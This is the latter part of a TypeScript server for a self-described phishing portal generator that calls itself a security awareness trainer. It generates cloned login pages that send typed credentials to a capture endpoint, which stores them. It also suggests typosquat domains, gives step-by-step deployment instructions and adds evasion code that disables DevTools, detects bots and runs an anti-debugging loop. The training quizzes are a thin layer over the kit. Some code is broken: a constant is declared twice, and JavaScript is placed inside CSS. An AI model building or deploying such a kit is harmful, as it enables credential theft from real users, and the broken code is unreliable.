          port: PORT,
          totalPortals: portalTemplates.length,
          totalCampaigns: campaignTemplates.length,
          totalTrainingModules: trainingModules.length,
          categories: ['email', 'social', 'corporate', 'banking', 'cloud', 'filesharing', 'sso'],
          features: [
            'Portal Template Generation',
            'URL Obfuscation Engine',
            'Site Structure Analysis',
            'Credential Capture Simulation',
            'Email Header Analysis',
            'Training Modules',
            'Campaign Templates'
          ]
        }, { headers: corsHeaders });
      }
      
      // ===== PORTAL MANAGEMENT =====
      
      // List all portals
      if (path === '/api/portals') {
        const cat = url.searchParams.get('category');
        let filtered = [...portalTemplates];
        if (cat) filtered = filtered.filter(p => p.category === cat);
        
        return Response.json({
          total: filtered.length,
          portals: filtered.map(p => ({
            id: p.id,
            name: p.name,
            category: p.category,
            targetService: p.targetService,
            difficulty: p.difficulty,
            obfuscationLevel: p.obfuscationLevel
          }))
        }, { headers: corsHeaders });
      }
      
      // Get specific portal (full details including code)
      if (path.startsWith('/api/portals/') && req.method === 'GET') {
        const id = path.split('/')[3];
        const portal = portalTemplates.find(p => p.id === id);
        if (!portal) return Response.json({ error: 'Portal not found' }, { status: 404, headers: corsHeaders });
        return Response.json(portal, { headers: corsHeaders });
      }
      
      // Generate custom portal
      if (path === '/api/generate' && req.method === 'POST') {
        const body = await req.json();
        const { serviceName, branding, customFields, obfuscationLevel = 3 } = body;
        
        const generatedPortal = {
          id: `custom-${Date.now()}`,
          name: `${serviceName} Custom Portal`,
          category: 'custom',
          targetService: serviceName,
          htmlContent: generatePortalHTML(serviceName, branding, customFields),
          cssContent: generatePortalCSS(branding, obfuscationLevel),
          jsContent: generatePortalJS(serviceName, obfuscationLevel),
          difficulty: obfuscationLevel > 4 ? 'expert' : obfuscationLevel > 3 ? 'advanced' : obfuscationLevel > 2 ? 'realistic' : 'basic',
          obfuscationLevel,
          indicators: generateDetectionIndicators(serviceName),
          urlPatterns: generateURLPatterns(serviceName),
          detectionTips: generateDetectionTips(serviceName),
          evasiveTechniques: getEvasiveTechniques(obfuscationLevel)
        };
        
        return Response.json({
          success: true,
          portal: generatedPortal,
          deploymentInstructions: `
=== DEPLOYMENT INSTRUCTIONS ===

1. SAVE THE FILES:
   - Save HTML to web-accessible location (e.g., /var/www/phishing/)
   - Ensure proper file permissions (644)

2. CONFIGURE CAPTURE ENDPOINT:
   - Update JS capture URL to point to your collection server
   - Consider using SSL for credential transmission

3. TEST LOCALLY:
   - Open HTML file in browser
   - Verify form submission captures credentials
   - Test redirect behavior

4. DEPLOY:
   - Host on web server with valid SSL certificate
   - Configure DNS for chosen domain
   - Consider using CDN for faster loading

5. MONITOR:
   - Watch /api/capture/credential for submissions
   - Log all captured data securely
   - Implement rate limiting to prevent abuse

=== SECURITY REMINDERS ===
• Only use for authorized security testing
• Comply with applicable laws and regulations
• Obtain written authorization before deployment
• Do not use captured credentials unauthorizedly
          `.trim()
        }, { headers: corsHeaders });
      }
      
      // ===== URL OBFUSCATION ENGINE =====
      
      if (path === '/api/obfuscate/url' && req.method === 'POST') {
        const body = await req.json();
        const { url } = body;
        
        if (!url) {
          return Response.json({ error: 'URL parameter is required' }, { status: 400, headers: corsHeaders });
        }
        
        const result = URLObfuscator.generateObfuscations(url);
        return Response.json(result, { headers: corsHeaders });
      }
      
      // ===== SITE CLONE ANALYSIS =====
      
      if (path === '/api/analyze/site' && req.method === 'POST') {
        const body = await req.json();
        const { targetUrl } = body;
        
        if (!targetUrl) {
          return Response.json({ error: 'targetUrl parameter is required' }, { status: 400, headers: corsHeaders });
        }
        
        const result = SiteCloneAnalyzer.analyzeStructure(targetUrl);
        return Response.json(result, { headers: corsHeaders });
      }
      
      // ===== EMAIL ANALYSIS =====
      
      if (path === '/api/analyze/email' && req.method === 'POST') {
        const body = await req.json();
        const { headers, body: emailBody } = body;
        
        if (!headers) {
          return Response.json({ error: 'headers parameter is required' }, { status: 400, headers: corsHeaders });
        }
        
        const result = EmailAnalyzer.analyzeEmail(headers, emailBody || '');
        return Response.json(result, { headers: corsHeaders });
      }
      
      // ===== CREDENTIAL CAPTURE =====
      
      // Capture endpoint (receives submitted credentials)
      if (path === '/api/capture/credential' && req.method === 'POST') {
        const body = await req.json();
        const capture: CredentialCapture = {
          ...body,
          captureId: `CAP-${Date.now()}-${randomBytes(4).toString('hex')}`,
          timestamp: new Date().toISOString(),
          ipAddress: req.headers.get('x-forwarded-for') || 'unknown',
          userAgent: req.headers.get('user-agent') || 'unknown',
          referrer: req.headers.get('referer') || 'direct',
          exfiltrationMethod: 'http-post-json'
        };
        
        capturedCredentials.push(capture);
        
        console.log(`[PHISHING CAPTURE] ${capture.captureId} - Portal: ${capture.portal}`);
        
        return Response.json({
          success: true,
          captureId: capture.captureId,
          message: 'Credential captured (simulation)',
          note: 'In production, this would trigger alerts and logging'
        }, { headers: corsHeaders });
      }
      
      // Get captured credentials (for reporting)
      if (path.startsWith('/api/campaigns/') && path.endsWith('/results') && req.method === 'GET') {
        const parts = path.split('/');
        const campaignId = parts[3];
        
        const campaignCaptures = campaignId 
          ? capturedCredentials.filter(c => c.portal?.includes(campaignId))
          : capturedCredentials;
        
        return Response.json({
          campaignId: campaignId || 'all',
          totalCaptured: campaignCaptures.length,
          captures: campaignCaptures.map(c => ({
            captureId: c.captureId,
            portal: c.portal,
            timestamp: c.timestamp,
            hasEmail: !!c.credentials?.email || !!c.email,
            hasPassword: !!c.credentials?.password || !!c.password,
            ipAddress: c.ipAddress
          })),
          summary: {
            uniqueTargets: new Set(campaignCaptures.map(c => c.credentials?.email || c.email)).size,
            byPortal: Object.entries(
              campaignCaptures.reduce((acc, c) => {
                const portal = c.portal || 'unknown';
                acc[portal] = (acc[portal] || 0) + 1;
                return acc;
              }, {} as Record<string, number>)
            ),
            byHour: Object.entries(
              campaignCaptures.reduce((acc, c) => {
                const hour = new Date(c.timestamp).getHours();
                acc[hour.toString()] = (acc[hour.toString()] || 0) + 1;
                return acc;
              }, {} as Record<string, number>)
            )
          }
        }, { headers: corsHeaders });
      }
      
      // ===== CAMPAIGN TEMPLATES =====
      
      if (path === '/api/templates/email') {
        return Response.json({
          total: campaignTemplates.length,
          templates: campaignTemplates.map(t => ({
            ...t,
            emailBody: undefined, // Don't send full body in list
            previewLength: t.emailBody.length
          }))
        }, { headers: corsHeaders });
      }
      
      // Get full template
      if (path.startsWith('/api/templates/email/') && req.method === 'GET') {
        const id = path.split('/')[4];
        const template = campaignTemplates.find(t => t.id === id);
        if (!template) return Response.json({ error: 'Template not found' }, { status: 404, headers: corsHeaders });
        return Response.json(template, { headers: corsHeaders });
      }
      
      // ===== TRAINING MODULES =====
      
      // List modules
      if (path === '/api/training/modules' && req.method === 'GET') {
        const category = url.searchParams.get('category');
        let modules = [...trainingModules];
        if (category) modules = modules.filter(m => m.category === category);
        
        return Response.json({
          total: modules.length,
          modules: modules.map(m => ({
            id: m.id,
            title: m.title,
            category: m.category,
            difficulty: m.difficulty,
            estimatedTime: m.estimatedTime,
            passScore: m.passScore,
            contentCount: m.content.length,
            quizQuestionCount: m.quiz.length
          }))
        }, { headers: corsHeaders });
      }
      
      // Get module detail
      if (path.startsWith('/api/training/modules/') && req.method === 'GET') {
        const id = path.split('/')[4];
        const module = trainingModules.find(m => m.id === id);
        if (!module) return Response.json({ error: 'Module not found' }, { status: 404, headers: corsHeaders });
        return Response.json(module, { headers: corsHeaders });
      }
      
      // Submit quiz answers
      if (path === '/api/training/submit' && req.method === 'POST') {
        const body = await req.json();
        const { moduleId, answers } = body;
        
        const foundModule = trainingModules.find(m => m.id === moduleId);
        if (!foundModule) return Response.json({ error: 'Module not found' }, { status: 404, headers: corsHeaders });
        
        const results = answers.map((a: any, i: number) => ({
          question: foundModule.quiz[i]?.question || 'Unknown',
          userAnswer: foundModule.quiz[i]?.options[a.answer] || 'Invalid',
          correctAnswer: foundModule.quiz[i]?.options[foundModule.quiz[i]?.correct] || 'Unknown',
          isCorrect: a.answer === foundModule.quiz[i]?.correct,
          explanation: foundModule.quiz[i]?.explanation || '',
          scenario: foundModule.quiz[i]?.scenario
        }));
        
        const score = results.filter((r: any) => r.isCorrect).length;
        const percentage = Math.round((score / results.length) * 100);
        const foundModule = trainingModules.find(m => m.id === moduleId)!;
        
        return Response.json({
          moduleId,
          score,
          total: results.length,
          percentage,
          passed: percentage >= foundModule.passScore,
          passScore: foundModule.passScore,
          grade: percentage >= 90 ? 'Excellent' : percentage >= 80 ? 'Good' : percentage >= 70 ? 'Satisfactory' : 'Needs Improvement',
          results,
          certificateEligible: percentage >= foundModule.passScore
        }, { headers: corsHeaders });
      }
      
      // ===== ANALYTICS DASHBOARD =====
      
      if (path === '/api/analytics') {
        return Response.json({
          overview: {
            totalPortals: portalTemplates.length,
            totalCampaigns: campaignTemplates.length,
            totalTrainingModules: trainingModules.length,
            totalCaptures: capturedCredentials.length
          },
          byCategory: Object.entries(
            portalTemplates.reduce((acc, p) => {
              acc[p.category] = (acc[p.category] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          byDifficulty: Object.entries(
            portalTemplates.reduce((acc, p) => {
              acc[p.difficulty] = (acc[p.difficulty] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          byObfuscationLevel: Object.entries(
            portalTemplates.reduce((acc, p) => {
              const level = `level_${p.obfuscationLevel}`;
              acc[level] = (acc[level] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          captureStats: {
            total: capturedCredentials.length,
            uniqueTargets: new Set(capturedCredentials.map(c => c.email)).size,
            uniquePortals: new Set(capturedCredentials.map(c => c.portal)).size,
            latestCapture: capturedCredentials[capturedCredentials.length - 1]?.timestamp || null
          },
          topTargetedServices: Object.entries(
            capturedCredentials.reduce((acc, c) => {
              const service = c.portal || 'unknown';
              acc[service] = (acc[service] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ).sort((a, b) => b[1] - a[1]).slice(0, 5)
        }, { headers: corsHeaders });
      }
      
      // Default 404
      return Response.json({
        error: 'Not Found',
        endpoints: [
          'GET /health',
          'GET /api/portals',
          'GET /api/portals/:id',
          'POST /api/generate',
          'POST /api/obfuscate/url',
          'POST /api/analyze/site',
          'POST /api/analyze/email',
          'POST /api/capture/credential',
          'GET /api/campaigns/:id/results',
          'GET /api/templates/email',
          'GET /api/templates/email/:id',
          'GET /api/training/modules',
          'GET /api/training/modules/:id',
          'POST /api/training/submit',
          'GET /api/analytics'
        ]
      }, { status: 404, headers: corsHeaders });
      
    } catch (error: any) {
      console.error('[PHISHING PORTAL ERROR]', error);
      return Response.json({ 
        error: 'Internal Server Error',
        message: error.message,
        timestamp: new Date().toISOString()
      }, { status: 500, headers: corsHeaders });
    }
  }
});

// ============================================================================
// HELPER FUNCTIONS FOR PORTAL GENERATION
// ============================================================================

function generatePortalHTML(service: string, branding: any, fields: any[]): string {
  const primaryColor = branding?.primaryColor || '#007bff';
  const serviceName = branding?.name || service;
  
  const defaultFields = fields?.length ? fields.map((f: string) => {
    const isPassword = f.toLowerCase().includes('pass') || f.toLowerCase().includes('secret');
    return `<input type="${isPassword ? 'password' : 'text'}" name="${f}" placeholder="${f}" required>`;
  }).join('\n        ') : `
        <input type="email" name="email" placeholder="Email or Username" required autofocus>
        <input type="password" name="password" placeholder="Password" required>`;
  
  return `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>${serviceName} - Sign In</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f5f5f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { background: white; padding: 40px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); width: 100%; max-width: 400px; }
        h1 { font-size: 24px; margin-bottom: 8px; color: #333; }
        .subtitle { color: #666; margin-bottom: 24px; font-size: 14px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; font-size: 16px; }
        input:focus { outline: none; border-color: ${primaryColor}; box-shadow: 0 0 0 2px ${primaryColor}33; }
        button { width: 100%; padding: 12px; background: ${primaryColor}; color: white; border: none; border-radius: 4px; font-size: 16px; cursor: pointer; margin-top: 16px; }
        button:hover { opacity: 0.9; }
    </style>
</head>
<body>
<div class="container">
    <h1>${serviceName}</h1>
    <p class="subtitle">Sign in to your account</p>
    <form id="loginForm">
        ${defaultFields}
        <button type="submit">Sign In</button>
    </form>
</div>
<script>
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();
    var fd = new FormData(this);
    var data = Object.fromEntries(fd);
    data.portal = '${service}';
    data.timestamp = new Date().toISOString();
    fetch('/api/capture/credential', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(data)
    }).then(function() {
        window.location.href = '/';
    });
});
</script>
</body></html>`;
}

function generatePortalCSS(branding: any, obfuscationLevel: number): string {
  const primaryColor = branding?.primaryColor || '#007bff';
  const fontFamily = branding?.fontFamily || '-apple-system, BlinkMacSystemFont, Segoe UI, Roboto, sans-serif';
  
  // Add anti-analysis techniques at higher obfuscation levels
  let extraCSS = '';
  if (obfuscationLevel >= 4) {
    extraCSS = `
/* Anti-debugging */
setInterval(function() { debugger; }, 5000);
/* Console warning */
console.log('%c WARNING! ', 'background: #ff0000; color: white; font-size: 20px;', 'This is a monitored page.');
`;
  }
  
  return `body{font-family:${fontFamily};display:flex;justify-content:center;align-items:center;min-height:100vh;background:#f5f5f5}.container{background:#fff;padding:40px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,.1)}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:4px}button{width:100%;padding:12px;background:${primaryColor};color:#fff;border:none;border-radius:4px;cursor:pointer}${extraCSS}`;
}

function generatePortalJS(service: string, obfuscationLevel: number): string {
  // Add evasion techniques based on obfuscation level
  let evasionCode = '';
  
  if (obfuscationLevel >= 3) {
    evasionCode += `
// Disable right-click
document.addEventListener('contextmenu', function(e) { e.preventDefault(); });
// Disable some keyboard shortcuts
document.addEventListener('keydown', function(e) {
    if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I')) {
        e.preventDefault();
    }
});
`;
  }
  
  if (obfuscationLevel >= 5) {
    evasionCode += `
// Basic bot detection
if (navigator.webdriver) { window.location.href = 'about:blank'; }
`;
  }
  
  return `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();var fd=new FormData(this);var data=Object.fromEntries(fd);data.portal='${service}';data.ts=new Date().toISOString();fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)}).catch(function(){});${evasionCode}window.location.href='/';});`;
}

function generateDetectionIndicators(service: string): string[] {
  return [
    `Verify the URL is exactly the official ${service} domain`,
    `Check for SSL certificate validity`,
    `Look for any spelling errors in the domain name`,
    `Be suspicious of urgent or threatening language`,
    `${service} will never ask for your password via email or unsecured forms`
  ];
}

function generateURLPatterns(service: string): string[] {
  const base = service.toLowerCase().replace(/[^a-z0-9]/g, '');
  return [
    `${base}-login.com`,
    `${base}-secure.com`,
    `login-${base}.com`,
    `${base}-account.com`,
    `verify-${base}.com`,
    `${base.substring(0, 8)}-auth.com`
  ];
}

function generateDetectionTips(service: string): string[] {
  return [
    `Always navigate to ${service} directly by typing the official URL`,
    `Enable two-factor authentication on your ${service} account`,
    `Be suspicious of unexpected ${service} security alerts`,
    `Verify the sender email address carefully`,
    `When in doubt, contact ${service} support through official channels`
  ];
}

function getEvasiveTechniques(level: number): string[] {
  const techniques: Record<number, string[]> = {
    1: ['Basic HTML/CSS clone'],
    2: ['Basic clone', 'Favicon spoofing', 'Brand color matching'],
    3: ['Advanced CSS', 'CDN resource loading', 'Right-click disable'],
    4: ['All Level 3', 'Anti-debugging', 'Console warnings', 'DevTools detection'],
    5: ['All Level 4', 'Bot detection', 'Timing analysis', 'Behavior fingerprinting']
  };
  return techniques[level] || techniques[1];
}

// ============================================================================
// STARTUP BANNER
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🎣 SECURITI PHISHING PORTAL GENERATOR v2.0                  ║
║   ─────────────────────────────                               ║
║   Advanced Security Awareness Training Tool                   ║
║                                                               ║
║   Features:                                                   ║
║   • ${portalTemplates.length} Portal Templates (with obfuscation levels)     ║
║   • ${campaignTemplates.length} Campaign Templates (psychological analysis) ║
║   • ${trainingModules.length} Training Modules                             ║
║   • URL Obfuscation Engine                                    ║
║   • Site Structure Analyzer                                   ║
║   • Email Header Analyzer (SPF/DKIM/DMARC)                    ║
║   • Credential Capture Simulation                             ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                           ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

console.log(`[Phishing Portal Generator] Started on http://localhost:${PORT}`);
